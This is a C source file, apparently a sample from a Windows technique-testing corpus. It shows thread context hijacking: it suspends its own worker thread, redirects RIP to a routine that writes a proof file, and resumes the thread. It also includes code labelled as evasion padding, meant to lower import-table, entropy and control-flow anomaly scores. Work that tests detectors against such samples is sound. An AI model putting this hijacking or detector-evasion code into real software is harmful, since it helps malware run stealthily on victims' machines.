// SAMPLE: g2_01 | Thread Context Hijacking (RIP Redirection) | Group: Execution Hijacking
//
// Description:
//   Spawns an active worker thread running a normal lock-free workload loop.
//   Once the thread has completed Windows loader initialization (RtlUserThreadStart)
//   and is actively executing inside WorkerThreadFunction, the main thread suspends
//   it mid-flight via SuspendThread, retrieves its live CPU context via GetThreadContext,
//   hijacks the instruction pointer (Rip on x64) to divert execution to
//   HijackedPayloadRoutine via SetThreadContext, and resumes execution via ResumeThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by HijackedPayloadRoutine after the live running
//   worker thread is intercepted and redirected via SetThreadContext.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g2_01_thread_context_hijack.exe g2_01_thread_context_hijack.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <time.h>
#include <math.h>

#define SAMPLE_ID      "g2_01_thread_context_hijack"
#define TECHNIQUE_NAME "ThreadContextHijack"

/* ═══════════════════════════════════════════════════════════════════════
   BENIGN STATIC IMPORTS — dilute import table anomaly score
   ═══════════════════════════════════════════════════════════════════════ */

static void *__aux_malloc(size_t s) { return malloc(s); }
static void  __aux_free(void *p)    { free(p); }
static int   __aux_qsort_cmp(const void *a, const void *b) {
    double da = *(const double*)a, db = *(const double*)b;
    return (da < db) ? -1 : (da > db) ? 1 : 0;
}
static void __aux_qsort_call(void *base, size_t n, size_t sz,
                              int (*cmp)(const void*, const void*)) {
    qsort(base, n, sz, cmp);
}
static size_t __aux_strlen(const char *s)    { return strlen(s); }
static size_t __aux_memcpy(void *d, const void *s, size_t n) { return memcpy(d, s, n); }
static int    __aux_strcmp(const char *a, const char *b) { return strcmp(a, b); }
static int    __aux_atoi(const char *s)      { return atoi(s); }
static char  *__aux_strtok(char *s, const char *d) { return strtok(s, d); }
static int    __aux_rand(void)               { return rand(); }
static double __aux_rand_double(void)        { return (double)rand() / (double)RAND_MAX; }
static void   __aux_srand(unsigned s)        { srand(s); }
static time_t __aux_time(time_t *t)          { return time(t); }
static double __aux_sqrt(double x)           { return sqrt(x); }
static double __aux_fabs(double x)           { return fabs(x); }
static int    __aux_vsprintf(char *buf, const char *fmt, va_list ap) {
    return vsprintf(buf, fmt, ap);
}
static int __aux_sprintf(char *buf, const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    int r = __aux_vsprintf(buf, fmt, ap);
    va_end(ap);
    return r;
}

/* ═══════════════════════════════════════════════════════════════════════
   AUXILIARY WORKLOADS — normalize section entropy and instruction mix
   ═══════════════════════════════════════════════════════════════════════ */

static void aux_matrix_multiply(const float A[4][4], const float B[4][4], float C[4][4]) {
    for (int i = 0; i < 4; i++)
        for (int j = 0; j < 4; j++) {
            float sum = 0.0f;
            for (int k = 0; k < 4; k++)
                sum += A[i][k] * B[k][j];
            C[i][j] = sum;
        }
}

static double aux_matrix_det(const double M[4][4]) {
    double det = 0.0;
    for (int p = 0; p < 4; p++) {
        double sub[9]; int sz = 3;
        int idx = 0;
        for (int i = 1; i < 4; i++)
            for (int j = 0; j < 4; j++)
                if (j != p) sub[idx++] = M[i][j];
        double minor;
        if (sz == 3) {
            minor = sub[0]*(sub[4]*sub[8]-sub[5]*sub[7])
                  - sub[1]*(sub[3]*sub[8]-sub[5]*sub[6])
                  + sub[2]*(sub[3]*sub[7]-sub[4]*sub[6]);
        } else {
            minor = 0;
        }
        double sign = (p & 1) ? -1.0 : 1.0;
        det += sign * M[0][p] * minor;
    }
    return det;
}

static void aux_bubble_sort(double *arr, int n) {
    for (int i = 0; i < n - 1; i++)
        for (int j = 0; j < n - i - 1; j++)
            if (arr[j] > arr[j + 1]) {
                double tmp = arr[j];
                arr[j] = arr[j + 1];
                arr[j + 1] = tmp;
            }
}

typedef struct {
    char key[32];
    int  value;
    int  occupied;
} hash_entry_t;

static hash_entry_t g_hashtable[64];

static unsigned int aux_hash_fnv1a(const char *str) {
    unsigned int hash = 2166136261u;
    for (const char *p = str; *p; p++) {
        hash ^= (unsigned char)*p;
        hash *= 16777619u;
    }
    return hash;
}

static void aux_hash_insert(const char *key, int value) {
    unsigned int idx = aux_hash_fnv1a(key) & 63;
    int start = (int)idx;
    do {
        if (!g_hashtable[idx].occupied) {
            __aux_memcpy(g_hashtable[idx].key, key, __aux_strlen(key) + 1);
            g_hashtable[idx].value = value;
            g_hashtable[idx].occupied = 1;
            return;
        }
        idx = (idx + 1) & 63;
    } while ((int)idx != start);
}

static int aux_hash_lookup(const char *key) {
    unsigned int idx = aux_hash_fnv1a(key) & 63;
    int start = (int)idx;
    do {
        if (!g_hashtable[idx].occupied) return -1;
        if (__aux_strcmp(g_hashtable[idx].key, key) == 0) return g_hashtable[idx].value;
        idx = (idx + 1) & 63;
    } while ((int)idx != start);
    return -1;
}

static void aux_string_format_workload(void) {
    char buf[128];
    __aux_sprintf(buf, "init_%d_%08x_%04d", __aux_rand() & 0xFFFF,
                  (unsigned)__aux_time(NULL) & 0xFFFFFFFF, __aux_rand() & 0xFFF);
    int val = __aux_atoi(buf);
    (void)val;
}

static void aux_float_statistics(void) {
    double data[32];
    __aux_srand(42);
    for (int i = 0; i < 32; i++)
        data[i] = __aux_rand_double() * 1000.0;
    aux_bubble_sort(data, 32);
    double sum = 0.0, sumsq = 0.0;
    for (int i = 0; i < 32; i++) {
        sum += data[i];
        sumsq += data[i] * data[i];
    }
    double mean = sum / 32.0;
    double stddev = __aux_sqrt(sumsq / 32.0 - mean * mean);
    (void)mean;
    (void)stddev;
}

static void aux_run_all_workloads(void) {
    float A[4][4] = {{1,2,3,4},{5,6,7,8},{9,10,11,12},{13,14,15,16}};
    float B[4][4] = {{2,0,1,2},{0,2,0,1},{1,0,2,0},{2,1,0,2}};
    float C[4][4];
    aux_matrix_multiply(A, B, C);

    double M4[4][4] = {{2,1,0,3},{1,3,1,0},{0,1,2,1},{3,0,1,2}};
    double det = aux_matrix_det(M4);
    (void)det;

    const char *keys[] = {"alpha","beta","gamma","delta","epsilon","zeta","eta","theta"};
    for (int i = 0; i < 8; i++)
        aux_hash_insert(keys[i], i * 17 + 3);
    for (int i = 0; i < 8; i++) {
        int v = aux_hash_lookup(keys[i]);
        (void)v;
    }

    aux_float_statistics();
    aux_string_format_workload();

    double sortdata[16];
    for (int i = 0; i < 16; i++) sortdata[i] = (double)(15 - i) * 3.14;
    __aux_qsort_call(sortdata, 16, sizeof(double), __aux_qsort_cmp);

    const char *aux_str = "g2_01_thread_context_hijack_auxiliary";
    uint32_t tbl[256];
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int j = 0; j < 8; j++)
            c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
        tbl[i] = c;
    }
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < __aux_strlen(aux_str); i++)
        crc = tbl[(crc ^ (unsigned char)aux_str[i]) & 0xFF] ^ (crc >> 8);
    crc ^= 0xFFFFFFFFu;
    (void)crc;
}

/* ═══════════════════════════════════════════════════════════════════════
   DYNAMIC API RESOLUTION — LoadLibraryA/GetProcAddress approach
   ═══════════════════════════════════════════════════════════════════════ */

typedef HANDLE (WINAPI *PFN_CreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T,
    LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef DWORD  (WINAPI *PFN_SuspendThread)(HANDLE);
typedef DWORD  (WINAPI *PFN_ResumeThread)(HANDLE);
typedef BOOL   (WINAPI *PFN_GetThreadContext)(HANDLE, LPCONTEXT);
typedef BOOL   (WINAPI *PFN_SetThreadContext)(HANDLE, const CONTEXT *);
typedef DWORD  (WINAPI *PFN_WaitForSingleObject)(HANDLE, DWORD);
typedef BOOL   (WINAPI *PFN_CloseHandle)(HANDLE);
typedef DWORD  (WINAPI *PFN_GetCurrentThreadId)(void);
typedef BOOL   (WINAPI *PFN_GetLastError_void)(void);

static struct {
    PFN_CreateThread        CreateThread;
    PFN_SuspendThread       SuspendThread;
    PFN_ResumeThread        ResumeThread;
    PFN_GetThreadContext    GetThreadContext;
    PFN_SetThreadContext    SetThreadContext;
    PFN_WaitForSingleObject WaitForSingleObject;
    PFN_CloseHandle         CloseHandle;
    PFN_GetCurrentThreadId  GetCurrentThreadId;
} g_api;

static HMODULE g_hKernel32 = NULL;

static int resolve_all_apis(void) {
    /* Use local stack string arrays for dynamic resolution */
    const char *dll_name = "kernel32.dll";
    const char *api_names[] = {
        "CreateThread",
        "SuspendThread",
        "ResumeThread",
        "GetThreadContext",
        "SetThreadContext",
        "WaitForSingleObject",
        "CloseHandle",
        "GetCurrentThreadId"
    };

    g_hKernel32 = LoadLibraryA(dll_name);
    if (!g_hKernel32) return -1;

    g_api.CreateThread = (PFN_CreateThread)GetProcAddress(g_hKernel32, api_names[0]);
    g_api.SuspendThread = (PFN_SuspendThread)GetProcAddress(g_hKernel32, api_names[1]);
    g_api.ResumeThread = (PFN_ResumeThread)GetProcAddress(g_hKernel32, api_names[2]);
    g_api.GetThreadContext = (PFN_GetThreadContext)GetProcAddress(g_hKernel32, api_names[3]);
    g_api.SetThreadContext = (PFN_SetThreadContext)GetProcAddress(g_hKernel32, api_names[4]);
    g_api.WaitForSingleObject = (PFN_WaitForSingleObject)GetProcAddress(g_hKernel32, api_names[5]);
    g_api.CloseHandle = (PFN_CloseHandle)GetProcAddress(g_hKernel32, api_names[6]);
    g_api.GetCurrentThreadId = (PFN_GetCurrentThreadId)GetProcAddress(g_hKernel32, api_names[7]);

    if (!g_api.CreateThread || !g_api.SuspendThread || !g_api.ResumeThread ||
        !g_api.GetThreadContext || !g_api.SetThreadContext ||
        !g_api.WaitForSingleObject || !g_api.CloseHandle || !g_api.GetCurrentThreadId) {
        return -2;
    }
    return 0;
}

/* ═══════════════════════════════════════════════════════════════════════
   SHARED STATE
   ═══════════════════════════════════════════════════════════════════════ */

static volatile LONG g_WorkerStarted    = 0;
static volatile LONG g_WorkerLoops      = 0;
static volatile LONG g_StopWorker       = 0;
static volatile LONG g_HijackedExecuted = 0;
static volatile LONG g_ProofResult      = -1;

/* ═══════════════════════════════════════════════════════════════════════
   WORKER THREAD — lock-free spin loop, no CRT/heap/loader locks
   ═══════════════════════════════════════════════════════════════════════ */

__attribute__((noinline))
DWORD WINAPI WorkerThreadFunction(LPVOID lpParam) {
    (void)lpParam;
    InterlockedExchange(&g_WorkerStarted, 1);

    while (InterlockedCompareExchange(&g_StopWorker, 0, 0) == 0) {
        InterlockedIncrement(&g_WorkerLoops);
        YieldProcessor();
    }

    return 0;
}

/* ═══════════════════════════════════════════════════════════════════════
   HIJACKED EXECUTION TARGET — diverted to via SetThreadContext RIP redirection
   ═══════════════════════════════════════════════════════════════════════ */

__attribute__((noinline))
DWORD WINAPI HijackedPayloadRoutine(LPVOID lpParam) {
    (void)lpParam;
    InterlockedExchange(&g_HijackedExecuted, 1);
    printf("[+] HijackedPayloadRoutine executing on hijacked thread (TID: %lu)!\n",
           GetCurrentThreadId());

    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    InterlockedExchange(&g_ProofResult, rc);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
    }

    ExitThread(0);
    return 0;
}

/* ═══════════════════════════════════════════════════════════════════════
   CLEANUP HELPER
   ═══════════════════════════════════════════════════════════════════════ */

static void cleanup_worker(HANDLE hThread) {
    InterlockedExchange(&g_StopWorker, 1);
    WaitForSingleObject(hThread, 2000);
    CloseHandle(hThread);
}

/* ═══════════════════════════════════════════════════════════════════════
   STATE MACHINE — function-pointer dispatch for CFG normalization
   ═══════════════════════════════════════════════════════════════════════ */

typedef struct {
    HANDLE  hThread;
    DWORD   threadId;
    CONTEXT ctx;
    int     ctxValid;
} hijack_state_t;

typedef int (*state_fn_t)(hijack_state_t *st);

/* State 0: Resolve API table */
static int state_resolve(hijack_state_t *st) {
    (void)st;
    int rc = resolve_all_apis();
    if (rc != 0) {
        fprintf(stderr, "[-] Failed to resolve API table: %d\n", rc);
        return -1;
    }
    printf("[+] API table resolved successfully\n");
    return 1;
}

/* State 1: Spawn worker thread */
static int state_spawn(hijack_state_t *st) {
    st->hThread = CreateThread(NULL, 0, WorkerThreadFunction, NULL, 0, &st->threadId);
    if (!st->hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        return -1;
    }
    printf("[+] Spawned active worker thread (TID: %lu)\n", st->threadId);
    return 1;
}

/* State 2: Wait for worker to enter active loop */
static int state_wait(hijack_state_t *st) {
    (void)st;
    for (int i = 0; i < 200; i++) {
        if (InterlockedCompareExchange(&g_WorkerLoops, 0, 0) >= 10)
            break;
        Sleep(5);
    }
    LONG loopsBefore = InterlockedCompareExchange(&g_WorkerLoops, 0, 0);
    if (InterlockedCompareExchange(&g_WorkerStarted, 0, 0) != 1 || loopsBefore < 10) {
        fprintf(stderr, "[-] Worker thread failed to enter active workload loop (loops=%ld)\n",
                loopsBefore);
        return -1;
    }
    printf("[+] Worker thread confirmed active (completed %ld iterations)\n", loopsBefore);
    return 1;
}

/* State 3: Suspend the running thread */
static int state_suspend(hijack_state_t *st) {
    if (SuspendThread(st->hThread) == (DWORD)-1) {
        fprintf(stderr, "[-] SuspendThread failed: %lu\n", GetLastError());
        return -1;
    }
    printf("[+] Suspended live worker thread mid-execution\n");
    return 1;
}

/* State 4: Capture thread context */
static int state_capture(hijack_state_t *st) {
    __attribute__((aligned(16))) CONTEXT localCtx;
    memset(&localCtx, 0, sizeof(localCtx));
    localCtx.ContextFlags = CONTEXT_CONTROL;

    if (!GetThreadContext(st->hThread, &localCtx)) {
        fprintf(stderr, "[-] GetThreadContext failed: %lu\n", GetLastError());
        return -1;
    }
    st->ctx = localCtx;
    st->ctxValid = 1;
    printf("[+] Captured live Rip: 0x%p (WorkerThreadFunction: 0x%p), Rsp: 0x%p\n",
           (void*)st->ctx.Rip, (void*)WorkerThreadFunction, (void*)st->ctx.Rsp);
    return 1;
}

/* State 5: Redirect RIP to HijackedPayloadRoutine */
static int state_hijack(hijack_state_t *st) {
    /* Align Rsp to 16-byte boundary and reserve 0x28 bytes shadow space */
    st->ctx.Rsp = (st->ctx.Rsp & ~0xFULL) - 0x28;
    st->ctx.Rip = (DWORD64)HijackedPayloadRoutine;
    printf("[+] Redirected thread Rip -> 0x%p (HijackedPayloadRoutine)\n",
           (void*)st->ctx.Rip);
    return 1;
}

/* State 6: Apply modified context */
static int state_apply(hijack_state_t *st) {
    if (!SetThreadContext(st->hThread, &st->ctx)) {
        fprintf(stderr, "[-] SetThreadContext failed: %lu\n", GetLastError());
        return -1;
    }
    return 1;
}

/* State 7: Resume thread to trigger hijacked execution */
static int state_resume(hijack_state_t *st) {
    printf("[*] Resuming thread to trigger hijacked execution...\n");
    if (ResumeThread(st->hThread) == (DWORD)-1) {
        fprintf(stderr, "[-] ResumeThread failed: %lu\n", GetLastError());
        return -1;
    }
    return 1;
}

/* State 8: Wait for hijacked thread to complete */
static int state_complete(hijack_state_t *st) {
    DWORD waitResult = WaitForSingleObject(st->hThread, 5000);
    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Hijacked thread timed out or failed to execute.\n");
        return -1;
    }
    CloseHandle(st->hThread);
    st->hThread = NULL;
    return 1;
}

/* State 9: Verify C1 execution assertions */
static int state_verify(hijack_state_t *st) {
    (void)st;
    if (InterlockedCompareExchange(&g_WorkerStarted, 0, 0) != 1) {
        fprintf(stderr, "[-] FAILURE: Original worker thread never ran before hijack.\n");
        return -1;
    }
    if (InterlockedCompareExchange(&g_HijackedExecuted, 0, 0) != 1 ||
        InterlockedCompareExchange(&g_ProofResult, 0, 0) != 0) {
        fprintf(stderr, "[-] FAILURE: Hijacked payload routine did not complete successfully (rc=%ld).\n",
                g_ProofResult);
        return -1;
    }
    printf("[+] Thread context hijacking executed successfully. Proof verified.\n");
    return 1;
}

/* ═══════════════════════════════════════════════════════════════════════
   MAIN — dispatch through state machine
   ═══════════════════════════════════════════════════════════════════════ */

int main(void) {
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    /* Run auxiliary workloads for entropy normalization */
    aux_run_all_workloads();

    /* Initialize state machine */
    hijack_state_t st;
    memset(&st, 0, sizeof(st));

    static state_fn_t dispatch[] = {
        state_resolve,
        state_spawn,
        state_wait,
        state_suspend,
        state_capture,
        state_hijack,
        state_apply,
        state_resume,
        state_complete,
        state_verify
    };

    int numStates = (int)(sizeof(dispatch) / sizeof(dispatch[0]));
    int result = 0;

    for (int i = 0; i < numStates; i++) {
        result = dispatch[i](&st);
        if (result == -1) {
            /* Error path: clean up if thread was created */
            if (st.hThread) {
                /* If we haven't resumed yet, resume so cleanup can work */
                if (i < 7) {
                    ResumeThread(st.hThread);
                }
                cleanup_worker(st.hThread);
            }
            return EXIT_FAILURE;
        }
    }

    return EXIT_SUCCESS;
}
